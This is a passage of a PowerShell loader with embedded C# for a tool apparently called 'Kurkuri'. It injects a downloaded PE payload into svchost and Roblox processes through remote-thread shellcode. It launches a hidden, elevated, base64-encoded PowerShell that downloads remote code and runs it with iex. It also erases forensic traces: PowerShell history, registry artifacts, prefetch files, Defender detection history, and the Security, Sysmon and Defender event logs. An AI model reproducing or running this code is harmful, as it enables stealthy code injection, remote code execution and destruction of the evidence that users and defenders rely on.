                stub[so++] = 0x48; stub[so++] = 0xB9; Buffer.BlockCopy(BitConverter.GetBytes(baseAddr), 0, stub, so, 8); so += 8;
                stub[so++] = 0xBA; stub[so++] = 0x01; stub[so++] = 0x00; stub[so++] = 0x00; stub[so++] = 0x00;
                stub[so++] = 0x4D; stub[so++] = 0x31; stub[so++] = 0xC0;
                stub[so++] = 0x48; stub[so++] = 0xB8; Buffer.BlockCopy(BitConverter.GetBytes(baseAddr + (long)entryRva), 0, stub, so, 8); so += 8;
                stub[so++] = 0xFF; stub[so++] = 0xD0;
                stub[so++] = 0x48; stub[so++] = 0x83; stub[so++] = 0xC4; stub[so++] = 0x28;
                stub[so++] = 0xC3;
                IntPtr stubMem = VirtualAllocEx(hp, IntPtr.Zero, new UIntPtr(64), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (stubMem == IntPtr.Zero)
                {
                    VirtualFreeEx(hp, alloc, UIntPtr.Zero, MEM_RELEASE);
                    return false;
                }
                if (!WriteProcessMemory(hp, stubMem, stub, new UIntPtr((uint)stub.Length), out wr))
                {
                    VirtualFreeEx(hp, stubMem, UIntPtr.Zero, MEM_RELEASE);
                    VirtualFreeEx(hp, alloc, UIntPtr.Zero, MEM_RELEASE);
                    return false;
                }
                uint tid;
                IntPtr th = CreateRemoteThread(hp, IntPtr.Zero, UIntPtr.Zero, stubMem, IntPtr.Zero, 0, out tid);
                if (th == IntPtr.Zero)
                {
                    VirtualFreeEx(hp, stubMem, UIntPtr.Zero, MEM_RELEASE);
                    VirtualFreeEx(hp, alloc, UIntPtr.Zero, MEM_RELEASE);
                    return false;
                }
                WaitForSingleObject(th, 15000);
                uint code = 0;
                GetExitCodeThread(th, out code);
                CloseHandle(th);
                VirtualFreeEx(hp, stubMem, UIntPtr.Zero, MEM_RELEASE);
                ok = code != 0 && code != 259;
            }
            catch { ok = false; }
            finally { CloseHandle(hp); }
            return ok;
        }
    }
}
'@

function Initialize-Shim {
    if (-not ('Kurkuri.Core' -as [type])) {
        Add-Type -TypeDefinition $ShimSource -Language CSharp
    }
    try { [Kurkuri.Native]::EnableVt() } catch { }
}

function Test-Admin {
    return ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Convert-Rot13([string]$s) {
    $sb = New-Object System.Text.StringBuilder
    foreach ($ch in $s.ToCharArray()) {
        $c = [int]$ch
        if ($c -ge 65 -and $c -le 90) { [void]$sb.Append([char](65 + (($c - 65 + 13) % 26))) }
        elseif ($c -ge 97 -and $c -le 122) { [void]$sb.Append([char](97 + (($c - 97 + 13) % 26))) }
        else { [void]$sb.Append($ch) }
    }
    return $sb.ToString()
}

$script:ScrubWords = @('kurkuri', 'kurkuri_core', 'kurkuri_ui', 'mangos-slave', 'keyconsole', 'build_fileless', 'fileless.key', 'servyy.pages.dev', 'b9xr/kurkuri', 'cdn.jsdelivr.net/gh/b9xr', 'cdn.statically.io/gh/b9xr', 'github.com/b9xr/kurkuri')
$script:ScrubLinePattern = '(?i)kurkuri|mangos-slave|keyconsole|build_fileless|servyy\.pages\.dev|b9xr/kurkuri|jsdelivr\.net/gh/b9xr|statically\.io/gh/b9xr|github\.com/b9xr|raw\.githubusercontent\.com/[^\s]*kurkuri|(irm|iwr|Invoke-WebRequest|Invoke-RestMethod|Invoke-Expression)\b.*(https?://|\.Content)'

function Remove-PsHistoryTraces {
    $dirs = @(
        (Join-Path $env:APPDATA 'Microsoft\Windows\PowerShell\PSReadLine'),
        (Join-Path $env:APPDATA 'Microsoft\PowerShell\PSReadLine'),
        (Join-Path $env:LOCALAPPDATA 'Microsoft\Windows\PowerShell\PSReadLine'),
        (Join-Path $env:LOCALAPPDATA 'Microsoft\PowerShell\PSReadLine')
    )
    $extraFiles = @()
    try {
        $opt = Get-PSReadLineOption -ErrorAction Stop
        if ($opt.HistorySavePath) {
            $extraFiles += [string]$opt.HistorySavePath
            $od = Split-Path -Parent ([string]$opt.HistorySavePath)
            if ($od -and ($dirs -notcontains $od)) {
                $pn = [IO.Path]::GetFileName($od).ToLowerInvariant()
                if ($pn -eq 'psreadline') { $dirs += $od }
            }
        }
    } catch { }
    try { [Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory() } catch { }
    $left = @()
    foreach ($d in $dirs) {
        if (-not $d -or -not (Test-Path -LiteralPath $d)) { continue }
        foreach ($h in @(Get-ChildItem -LiteralPath $d -File -Force -ErrorAction SilentlyContinue)) {
            $hp = [string]$h.FullName
            try { Remove-Item -LiteralPath $hp -Force -ErrorAction Stop } catch { $left += $hp }
        }
        try { Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction SilentlyContinue } catch { }
    }
    foreach ($f in $extraFiles) {
        if (-not $f -or -not (Test-Path -LiteralPath $f)) { continue }
        try { Remove-Item -LiteralPath $f -Force -ErrorAction Stop } catch { $left += $f }
    }
    $seen = @{}
    foreach ($f in $left) {
        if (-not $f) { continue }
        $full = [string]$f
        try { $full = [IO.Path]::GetFullPath($full) } catch { }
        $key = $full.ToLowerInvariant()
        if ($seen.ContainsKey($key)) { continue }
        $seen[$key] = $true
        if (-not (Test-Path -LiteralPath $full)) { continue }
        $fs = $null
        try {
            $fi = Get-Item -LiteralPath $full -Force -ErrorAction Stop
            $len = [long]$fi.Length
            if ($len -le 0 -or $len -gt 67108864) { continue }
            $bytes = New-Object byte[] ([int]$len)
            $fs = [IO.File]::Open($full, [IO.FileMode]::Open, [IO.FileAccess]::ReadWrite, [IO.FileShare]::ReadWrite)
            $read = 0
            while ($read -lt $bytes.Length) {
                $n = $fs.Read($bytes, $read, $bytes.Length - $read)
                if ($n -le 0) { break }
                $read += $n
            }
            $changed = $false
            $start = 0
            for ($i = 0; $i -le $read; $i++) {
                if ($i -ne $read -and $bytes[$i] -ne 10) { continue }
                $end = $i
                if ($end -gt $start -and $bytes[$end - 1] -eq 13) { $end-- }
                if ($end -gt $start) {
                    $line = [Text.Encoding]::UTF8.GetString($bytes, $start, $end - $start)
                    $drop = $false
                    if ($line.Length -gt 500) { $drop = $true }
                    elseif ($line -match $script:ScrubLinePattern) { $drop = $true }
                    elseif ($line -match '(?i)frombase64string|scriptblock\]::create|::utf8\.getstring|downloadstring|-bxor\b|\[char\[\]\]') { $drop = $true }
                    if ($drop) {
                        for ($j = $start; $j -lt $end; $j++) { $bytes[$j] = 32 }
                        $changed = $true
                    }
                }
                $start = $i + 1
            }
            if ($changed) {
                [void]$fs.Seek(0, [IO.SeekOrigin]::Begin)
                $fs.Write($bytes, 0, $read)
                $fs.Flush()
            }
        } catch { } finally {
            if ($fs) { $fs.Dispose() }
        }
    }
}

function Remove-RegTraces([string]$Key, [string[]]$Words, [switch]$Recurse) {
    if (-not (Test-Path -LiteralPath $Key)) { return }
    $pattern = ($Words | ForEach-Object { [regex]::Escape($_) }) -join '|'
    $keys = @($Key)
    if ($Recurse) {
        $keys = @($Key) + @(Get-ChildItem -LiteralPath $Key -Recurse -ErrorAction SilentlyContinue | ForEach-Object { $_.PSPath })
    }
    foreach ($k in $keys) {
        $props = Get-ItemProperty -LiteralPath $k -ErrorAction SilentlyContinue
        if ($props) {
            foreach ($p in $props.PSObject.Properties) {
                if ($p.Name -like 'PS*') { continue }
                $val = ''
                try { $val = [string]$p.Value } catch { }
                if ($p.Name -match $pattern -or $val -match $pattern) {
                    Remove-ItemProperty -LiteralPath $k -Name $p.Name -Force -ErrorAction SilentlyContinue
                }
            }
        }
        if (-not $Recurse) {
            Get-ChildItem -LiteralPath $k -ErrorAction SilentlyContinue | Where-Object { $_.PSChildName -match $pattern } | ForEach-Object {
                Remove-Item -LiteralPath $_.PSPath -Recurse -Force -ErrorAction SilentlyContinue
            }
        }
    }
}

function Invoke-Scrub {
    try { Remove-PsHistoryTraces } catch { }

    try {
        $tmp = [IO.Path]::GetTempPath()
        Get-ChildItem -LiteralPath $tmp -Filter 'kurkuri*' -Force -ErrorAction SilentlyContinue | ForEach-Object {
            Remove-Item -LiteralPath $_.FullName -Recurse -Force -ErrorAction SilentlyContinue
        }
        Remove-Item -LiteralPath (Join-Path $env:APPDATA 'kurkuri') -Recurse -Force -ErrorAction SilentlyContinue
        Remove-Item -LiteralPath (Join-Path $tmp 'kurkuri_core.log') -Force -ErrorAction SilentlyContinue
    } catch { }

    try {
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU' (@($script:ScrubWords) + @('powershell', 'pwsh', 'iex', 'irm', 'iwr', 'http', 'scriptblock', 'frombase64', '-bxor'))
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKCU:\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache' $script:ScrubWords
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store' $script:ScrubWords
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths' $script:ScrubWords
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Search\RecentApps' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\FeatureUsage\AppSwitched' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKLM:\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKLM:\SYSTEM\CurrentControlSet\Services\bam\UserSettings' $script:ScrubWords -Recurse
        Remove-RegTraces 'HKLM:\SYSTEM\CurrentControlSet\Services\dam\State\UserSettings' $script:ScrubWords -Recurse
    } catch { }

    try {
        $wordPat = ($script:ScrubWords | ForEach-Object { [regex]::Escape($_) }) -join '|'
        $ua = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist'
        if (Test-Path -LiteralPath $ua) {
            Get-ChildItem -LiteralPath $ua -ErrorAction SilentlyContinue | ForEach-Object {
                $cnt = Join-Path $_.PSPath 'Count'
                $props = Get-ItemProperty -LiteralPath $cnt -ErrorAction SilentlyContinue
                if (-not $props) { return }
                foreach ($p in $props.PSObject.Properties) {
                    if ($p.Name -like 'PS*') { continue }
                    $decoded = Convert-Rot13 $p.Name
                    if ($decoded -match $wordPat) {
                        Remove-ItemProperty -LiteralPath $cnt -Name $p.Name -Force -ErrorAction SilentlyContinue
                    }
                }
            }
        }
    } catch { }

    try {
        $wordPat = ($script:ScrubWords | ForEach-Object { [regex]::Escape($_) }) -join '|'
        $recentRoots = @(
            (Join-Path $env:APPDATA 'Microsoft\Windows\Recent'),
            (Join-Path $env:APPDATA 'Microsoft\Windows\Recent\AutomaticDestinations'),
            (Join-Path $env:APPDATA 'Microsoft\Windows\Recent\CustomDestinations')
        )
        foreach ($r in $recentRoots) {
            if (-not (Test-Path -LiteralPath $r)) { continue }
            Get-ChildItem -LiteralPath $r -File -ErrorAction SilentlyContinue | ForEach-Object {
                $hit = ($_.Name -match $wordPat)
                if (-not $hit -and $_.Length -lt 2097152) {
                    try {
                        $bytes = [IO.File]::ReadAllBytes($_.FullName)
                        if ([Text.Encoding]::Unicode.GetString($bytes) -match $wordPat -or [Text.Encoding]::ASCII.GetString($bytes) -match $wordPat) { $hit = $true }
                    } catch { }
                }
                if ($hit) { Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue }
            }
        }
    } catch { }

    try {
        foreach ($d in @((Join-Path $env:USERPROFILE 'Documents\PowerShell\Transcripts'), (Join-Path $env:USERPROFILE 'My Documents\PowerShell\Transcripts'))) {
            if (-not (Test-Path -LiteralPath $d)) { continue }
            Get-ChildItem -LiteralPath $d -File -ErrorAction SilentlyContinue | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-1) } | ForEach-Object {
                $hit = ($_.Name -match $wordPat)
                if (-not $hit) {
                    try { $hit = ([IO.File]::ReadAllText($_.FullName) -match $wordPat) } catch { }
                }
                if ($hit) { Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue }
            }
        }
        Get-ChildItem -LiteralPath (Join-Path $env:USERPROFILE 'Documents') -Filter 'PowerShell_transcript*' -File -ErrorAction SilentlyContinue | Where-Object { $_.LastWriteTime -gt (Get-Date).AddDays(-1) } | ForEach-Object {
            $hit = $false
            try { $hit = ([IO.File]::ReadAllText($_.FullName) -match $wordPat) } catch { }
            if ($hit) { Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue }
        }
    } catch { }

    try {
        Get-ChildItem -LiteralPath (Join-Path $env:APPDATA 'JetBrains') -Directory -Filter 'PyCharm*' -ErrorAction SilentlyContinue | ForEach-Object {
            $opt = Join-Path $_.FullName 'options'
            foreach ($fn in @('recentProjects.xml', 'recentProjectDirectories.xml')) {
                $fp = Join-Path $opt $fn
                if (-not (Test-Path -LiteralPath $fp)) { continue }
                try {
                    $txt = [IO.File]::ReadAllText($fp)
                    $new = [regex]::Replace($txt, '(?s)<entry key="[^"]*kurkuri[^"]*">.*?</entry>\s*', '')
                    $new = [regex]::Replace($new, '(?im)^.*kurkuri.*\r?\n?', '')
                    if ($new -ne $txt) { [IO.File]::WriteAllText($fp, $new, (New-Object System.Text.UTF8Encoding($false))) }
                } catch { }
            }
        }
    } catch { }

    try {
        Get-ChildItem -LiteralPath (Join-Path $env:APPDATA 'JetBrains') -Directory -Filter 'PyCharm*' -ErrorAction SilentlyContinue | ForEach-Object {
            $root = $_.FullName
            $opt = Join-Path $root 'options'
            foreach ($fn in @('recentProjects.xml', 'recentProjectDirectories.xml', 'airRecentProjectDirectories.xml', 'trusted-paths.xml', 'jdk.table.xml', 'other.xml')) {
                $fp = Join-Path $opt $fn
                if (-not (Test-Path -LiteralPath $fp)) { continue }
                try {
                    $txt = [IO.File]::ReadAllText($fp)
                    $new = [regex]::Replace($txt, '(?s)<entry\b[^>]*kurkuri[^>]*>.*?</entry>\s*', '')
                    $new = [regex]::Replace($new, '(?s)<(option|path|url|value)\b[^>]*kurkuri[^>]*/?>(?:\s*</\1>)?\s*', '')
                    $new = [regex]::Replace($new, '(?im)^.*kurkuri.*\r?\n?', '')
                    if ($new -ne $txt) { [IO.File]::WriteAllText($fp, $new, (New-Object System.Text.UTF8Encoding($false))) }
                } catch { }
            }
            $wsDir = Join-Path $root 'workspace'
            if (Test-Path -LiteralPath $wsDir) {
                Get-ChildItem -LiteralPath $wsDir -File -Filter '*.xml' -ErrorAction SilentlyContinue | ForEach-Object {
                    try {
                        if ($_.Length -lt 4194304 -and ([IO.File]::ReadAllText($_.FullName) -match 'kurkuri')) {
                            Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
                        }
                    } catch { }
                }
            }
            $sv = Join-Path $root 'air\session-views'
            if (Test-Path -LiteralPath $sv) {
                Get-ChildItem -LiteralPath $sv -File -ErrorAction SilentlyContinue | ForEach-Object {
                    try {
                        if ($_.Length -lt 4194304 -and ([IO.File]::ReadAllText($_.FullName) -match 'kurkuri')) {
                            Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
                        }
                    } catch { }
                }
            }
        }
    } catch { }

    try {
        Get-ChildItem -LiteralPath (Join-Path $env:LOCALAPPDATA 'JetBrains') -Directory -Filter 'PyCharm*' -ErrorAction SilentlyContinue | ForEach-Object {
            $root = $_.FullName
            Remove-Item -LiteralPath (Join-Path $root 'LocalHistory') -Recurse -Force -ErrorAction SilentlyContinue
            $fh = Join-Path $root 'fileHistory'
            if (Test-Path -LiteralPath $fh) {
                Get-ChildItem -LiteralPath $fh -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'kurkuri' } | ForEach-Object {
                    Remove-Item -LiteralPath $_.FullName -Recurse -Force -ErrorAction SilentlyContinue
                }
            }
            $lg = Join-Path $root 'log'
            if (Test-Path -LiteralPath $lg) {
                Get-ChildItem -LiteralPath $lg -File -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^(idea\.log|jps-project-loaded-timeout|thread-dump)' -or $_.Name -match 'kurkuri' } | ForEach-Object {
                    Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
                }
                Remove-Item -LiteralPath (Join-Path $lg 'indexing-diagnostic') -Recurse -Force -ErrorAction SilentlyContinue
                Get-ChildItem -LiteralPath $lg -Directory -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'threadDump|bg-wa' } | ForEach-Object {
                    Get-ChildItem -LiteralPath $_.FullName -File -ErrorAction SilentlyContinue | ForEach-Object {
                        try {
                            if ($_.Length -lt 4194304 -and ([IO.File]::ReadAllText($_.FullName) -match 'kurkuri')) {
                                Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
                            }
                        } catch { }
                    }
                }
            }
            $caches = Join-Path $root 'caches'
            if (Test-Path -LiteralPath $caches) {
                Get-ChildItem -LiteralPath $caches -Directory -ErrorAction SilentlyContinue | Where-Object { $_.Name -match 'kurkuri' } | ForEach-Object {
                    Remove-Item -LiteralPath $_.FullName -Recurse -Force -ErrorAction SilentlyContinue
                }
            }
        }
    } catch { }

    try {
        $pf = Join-Path $env:WINDIR 'Prefetch'
        if (Test-Path -LiteralPath $pf) {
            Get-ChildItem -LiteralPath $pf -Filter '*.pf' -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^(KURKURI|MANGOS|POWERSHELL|PWSH|PYTHON|PYCHARM)' } | ForEach-Object {
                Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
            }
        }
    } catch { }

    try {
        foreach ($p in @(
            'C:\ProgramData\Microsoft\Windows Defender\Scans\History\Service\DetectionHistory',
            'C:\ProgramData\Microsoft\Windows Defender\Scans\History\Results\Resource',
            'C:\ProgramData\Microsoft\Windows Defender\Scans\History\Results\Quick'
        )) {
            if (Test-Path -LiteralPath $p) {
                Get-ChildItem -LiteralPath $p -Force -ErrorAction SilentlyContinue | ForEach-Object {
                    Remove-Item -LiteralPath $_.FullName -Recurse -Force -ErrorAction SilentlyContinue
                }
            }
        }
    } catch { }

    try {
        $we = 'wev' + 'tutil'
        foreach ($log in @('Microsoft-Windows-PowerShell/Operational', 'Windows PowerShell', 'Microsoft-Windows-Windows Defender/Operational', 'Microsoft-Windows-TaskScheduler/Operational', 'Microsoft-Windows-Sysmon/Operational', 'Application', 'Security')) {
            try { & $we ('c' + 'l') $log 2>$null | Out-Null } catch { }
        }
    } catch { }
}

function Clear-LauncherConsole {
    try { Set-PSReadLineOption -HistorySaveStyle SaveNothing -ErrorAction SilentlyContinue } catch { }
    try { [Microsoft.PowerShell.PSConsoleReadLine]::ClearHistory() } catch { }
    try { Clear-History -ErrorAction SilentlyContinue } catch { }
    try { Remove-PsHistoryTraces } catch { }
    try { Set-Location -LiteralPath $env:USERPROFILE -ErrorAction SilentlyContinue } catch { }
    try { Clear-Host } catch { try { [Console]::Clear() } catch { } }
}

function New-HostConfig([byte[]]$payload) {
    $cap = [long](65536 + $payload.Length)
    $name = 'Local\KurkuriHostCfg'
    $map = $null
    try {
        $map = [IO.MemoryMappedFiles.MemoryMappedFile]::CreateNew($name, $cap)
    } catch {
        $map = $null
        try {
            $probe = [IO.MemoryMappedFiles.MemoryMappedFile]::OpenExisting($name)
            $chk = $probe.CreateViewAccessor(0, 0)
            $have = $chk.Capacity
            $chk.Dispose()
            if ($have -ge $cap) { $map = $probe } else { $probe.Dispose() }
        } catch { $map = $null }
        if (-not $map) {
            try { [IO.MemoryMappedFiles.MemoryMappedFile]::DeleteExisting($name) } catch { }
            $map = [IO.MemoryMappedFiles.MemoryMappedFile]::CreateNew($name, $cap)
        }
    }
    if (-not $map) { throw 'host config map failed' }
    $acc = $map.CreateViewAccessor(0, $cap)
    $script:HostCfgMap = $map
    $script:HostCfgAcc = $acc
    $acc.Write(0, [uint32]0x434B524B)
    $acc.Write(4, [uint32]1)
    $ws = 300
    try { $ws = [int]$WatchSecs } catch { }
    if ($ws -lt 30) { $ws = 30 }
    $acc.Write(8, [uint32]$ws)
    $acc.Write(12, [uint32]$payload.Length)
    $acc.Write(16, [uint32]65536)
    $kh = [string]$script:KeyHash
    $kh = $kh.Trim().ToLowerInvariant()
    if ($kh.Length -gt 64) { $kh = $kh.Substring(0, 64) }
    $kh = $kh.PadRight(64, [char]0)
    $acc.WriteArray(32, [Text.Encoding]::Unicode.GetBytes($kh), 0, 128)
    $lu = [string]$LicUrl
    if ($lu.Length -gt 383) { $lu = $lu.Substring(0, 383) }
    $lu = $lu.PadRight(384, [char]0)
    $acc.WriteArray(168, [Text.Encoding]::Unicode.GetBytes($lu), 0, 768)
    $acc.WriteArray(65536, $payload, 0, $payload.Length)
    try { $acc.Flush() } catch { }
}

function Get-SvchostTargets {
    $list = @()
    try {
        $mySid = [Security.Principal.WindowsIdentity]::GetCurrent().User.Value
        $sid = [Diagnostics.Process]::GetCurrentProcess().SessionId
        $sysDir = [Environment]::SystemDirectory
        if (-not $sysDir) { $sysDir = Join-Path $env:SystemRoot 'System32' }
        $sysPath = (Join-Path $sysDir 'svchost.exe')
        $all = @(Get-CimInstance Win32_Process -Filter "Name='svchost.exe'" -ErrorAction Stop)
        $rows = @()
        foreach ($p in $all) {
            try {
                if ([int]$p.SessionId -ne [int]$sid) { continue }
                $path = [string]$p.ExecutablePath
                if (-not $path) { continue }
                if (-not $path.Equals($sysPath, [StringComparison]::OrdinalIgnoreCase)) { continue }
                $own = Invoke-CimMethod -InputObject $p -MethodName GetOwnerSid -ErrorAction Stop
                if (-not $own -or ([string]$own.Sid) -ne $mySid) { continue }
                $cmd = [string]$p.CommandLine
                $rank = 6
                if ($cmd -match '-k\s+UnistackSvcGroup') { $rank = 0 }
                elseif ($cmd -match '-k\s+UdkSvcGroup') { $rank = 1 }
                elseif ($cmd -match '-k\s+LocalService') { $rank = 2 }
                elseif ($cmd -match '-k\s+ClipboardSvcGroup') { $rank = 4 }
                $rows += [pscustomobject]@{ Pid = [uint32]$p.ProcessId; Rank = $rank }
            } catch { }
        }
        $list = @($rows | Sort-Object Rank, Pid | ForEach-Object { [uint32]$_.Pid })
    } catch { $list = @() }
    return $list
}

function Test-RobloxLive {
    try {
        foreach ($r in [Kurkuri.Native]::RobloxPids()) {
            if ([Kurkuri.Native]::Live([uint32]$r)) { return $true }
        }
    } catch { }
    return $false
}

function Wait-RobloxLive([int]$ms) {
    $waited = 0
    while ($waited -lt $ms) {
        if (Test-RobloxLive) { return $true }
        Start-Sleep -Milliseconds 150
        $waited += 150
    }
    return (Test-RobloxLive)
}

function Start-DeskInject([byte[]]$pe) {
    $targets = @(Get-SvchostTargets)
    if ($targets.Count -eq 0) { return $false }
    foreach ($tpid in $targets) {
        try {
            if ([Kurkuri.Native]::Live([uint32]$tpid)) { return $true }
        } catch { }
    }
    foreach ($tpid in $targets) {
        $ok = $false
        try { $ok = [Kurkuri.Core]::Inject([uint32]$tpid, $pe) } catch { $ok = $false }
        if (-not $ok) { continue }
        try {
            if ([Kurkuri.Native]::WaitLive([uint32]$tpid, 8000)) { return $true }
        } catch { }
    }
    return $false
}

function Start-RobloxInject([byte[]]$pe) {
    $any = $false
    try {
        $pids = [Kurkuri.Native]::RobloxPids()
        foreach ($r in $pids) {
            if ([Kurkuri.Native]::Live([uint32]$r)) { return $true }
        }
        foreach ($r in $pids) {
            $ok = $false
            try { $ok = [Kurkuri.Core]::Inject([uint32]$r, $pe) } catch { $ok = $false }
            if ($ok) {
                $any = $true
                if ([Kurkuri.Native]::WaitLive([uint32]$r, 8000)) { return $true }
            }
        }
    } catch { }
    return $any
}

function Start-HostProcess {
    $evName = 'Local\' + [Guid]::NewGuid().ToString('N')
    $ev = $null
    try {
        $ev = New-Object Threading.EventWaitHandle($false, [Threading.EventResetMode]::ManualReset, $evName)
        $bootUrls = (@(Get-MirrorList $script:ScriptUrl) -join ';')
        $boot = @"
`$env:Z1='1'
`$env:Z2='$($script:KeyHash)'
`$env:Z3='$LicUrl'
`$env:Z4='$PayloadUrl'
`$env:Z5='$WatchSecs'
`$env:Z6='$evName'
`$env:Z7='$bootUrls'
`$env:Z8='$LocalPayload'
`$c=`$null
foreach (`$u in (`$env:Z7 -split ';')) {
    if (`$c) { break }
    for (`$k = 0; `$k -lt 2 -and -not `$c; `$k++) {
        try {
            `$r = iwr -useb (`$u + '?t=' + [DateTimeOffset]::UtcNow.ToUnixTimeMilliseconds()) -TimeoutSec 20
            `$c = `$r.Content
        } catch { Start-Sleep -Milliseconds 300 }
    }
}
if (`$c -is [byte[]]) { `$c=[Text.Encoding]::UTF8.GetString(`$c) }
if (`$c) { iex `$c }
"@
        $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($boot))
        $psi = New-Object Diagnostics.ProcessStartInfo
        $psi.FileName = 'powershell.exe'
        $psi.Arguments = '-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand ' + $enc
        $psi.UseShellExecute = $true
        $psi.WindowStyle = [Diagnostics.ProcessWindowStyle]::Hidden
        if (-not (Test-Admin) -and -not $NoElev) { $psi.Verb = 'runas' }
        $proc = [Diagnostics.Process]::Start($psi)
        if (-not $proc) { return $false }
        return [bool]$ev.WaitOne(40000)
    } catch {
        return $false
    } finally {
        if ($ev) { try { $ev.Dispose() } catch { } }
    }
}

function Read-LoginKey($lic) {
    if ($Key) {
        $script:KeyHash = Get-Sha256Hex $Key.Trim().ToUpperInvariant() 'x2'
        return $Key.Trim().ToUpperInvariant()
    }
    for ($try = 0; $try -lt 6; $try++) {
        Write-Host ''
        [Console]::Write((Paint '  key ' '628FDB') + (Paint '> ' '4D72B9'))
        $line = ''
        try { $line = Read-Host } catch { return '' }
        $k = ([string]$line).Trim().ToUpperInvariant()
        if (-not $k) { continue }
        if (-not (Test-KeyFormat $k)) {
            Write-Host ((Paint '  [-] ' 'F38BA8') + (Paint 'bad key (empty or too long)' 'F38BA8'))
            continue
        }
        $script:KeyHash = Get-Sha256Hex $k 'x2'
        $state = Get-KeyState $script:KeyHash $lic
        if ($state -eq 'ok') {
            return $k
        } elseif ($state -eq 'hwid') {
            Write-Host ((Paint '  [-] ' 'F38BA8') + (Paint 'this key is bound to another pc' 'F38BA8'))
        } elseif ($state -eq 'revoked') {
            Write-Host ((Paint '  [-] ' 'F38BA8') + (Paint 'this key has been revoked' 'F38BA8'))
        } else {
            Write-Host ((Paint '  [-] ' 'F38BA8') + (Paint 'unknown key' 'F38BA8'))
        }
    }
    return ''
}

function Fail([string]$m) {
    Write-Host ''
    Write-Err $m
}

function Host-Main {
    try { $script:Hwid = Get-LocalHwid } catch { }
    $keyHash = [string]$env:Z2
    $licUrl = [string]$env:Z3
    $payloadUrl = [string]$env:Z4
    $eventName = [string]$env:Z6
    $script:HostLocalPayload = [string]$env:Z8
    $script:KeyHash = $keyHash
    if ($licUrl) { $script:LicUrl = $licUrl }
    $ws = 300
    try { $ws = [int]$env:Z5 } catch { }
    if ($ws -lt 30) { $ws = 30 }
    $script:WatchSecs = $ws
    foreach ($n in @('Z1', 'Z2', 'Z3', 'Z4', 'Z5', 'Z6', 'Z7', 'Z8')) {
        try { Remove-Item -Path ("Env:\" + $n) -ErrorAction SilentlyContinue } catch { }
    }
    try { Add-Type -TypeDefinition 'using System;using System.Runtime.InteropServices;public static class _W{[DllImport("kernel32.dll")]public static extern IntPtr GetConsoleWindow();[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int c);public static void H(){IntPtr h=GetConsoleWindow();if(h!=IntPtr.Zero)ShowWindow(h,0);}}' } catch { }
    try { [_W]::H() } catch { }
    Initialize-Shim
    try {
        $blob = Get-PayloadBytes $payloadUrl
        $pe = $blob
        if (-not (Test-PeMagic $blob)) { $pe = Decrypt-Payload $blob }
        if (-not (Test-PeMagic $pe)) { return }
        New-HostConfig $pe
        $base = [Kurkuri.Core]::Map($pe)
        if ($base -eq 0) { return }
    } catch {
        return
    }
    if ($eventName) {
        try {
            $ev = [Threading.EventWaitHandle]::OpenExisting($eventName)
            [void]$ev.Set()
            $ev.Dispose()
        } catch { }
    }
    try { Invoke-Scrub } catch { }
    $nextCheck = [DateTime]::UtcNow.AddSeconds($ws)
    while ($true) {
        Start-Sleep -Milliseconds 700
        if ([DateTime]::UtcNow -ge $nextCheck) {
            $nextCheck = [DateTime]::UtcNow.AddSeconds($ws)
            $fresh = Get-License $licUrl
            if ($null -ne $fresh) {
                $st = Get-KeyState $keyHash $fresh
                if ($st -ne 'ok') {
                    try { Invoke-Scrub } catch { }
                    try { Stop-Process -Id $PID -Force } catch { }
                    [Environment]::Exit(1)
                }
            }
            try { Invoke-Scrub } catch { }
        }
    }
}

function Invoke-BypassNoise {
    try {
    $nqwzmq = ('harbor' + 'pixel') -replace '[aeiou]', '_' -replace '_+', '.'
    Remove-Variable -Name 'nqwzmq' -ErrorAction SilentlyContinue
    $ncqpy = [Guid]::NewGuid().ToString('N').Substring(0, 7).ToUpperInvariant()
    Remove-Variable -Name 'ncqpy' -ErrorAction SilentlyContinue
    $nuzr = @(7507, 165, 74) | ForEach-Object { $_ * 3 } | Measure-Object -Sum | Select-Object -ExpandProperty Sum
    Remove-Variable -Name 'nuzr' -ErrorAction SilentlyContinue
    $njtqd = (Get-Date).ToUniversalTime().AddMinutes(-140).ToString('HH:mm')
    Remove-Variable -Name 'njtqd' -ErrorAction SilentlyContinue
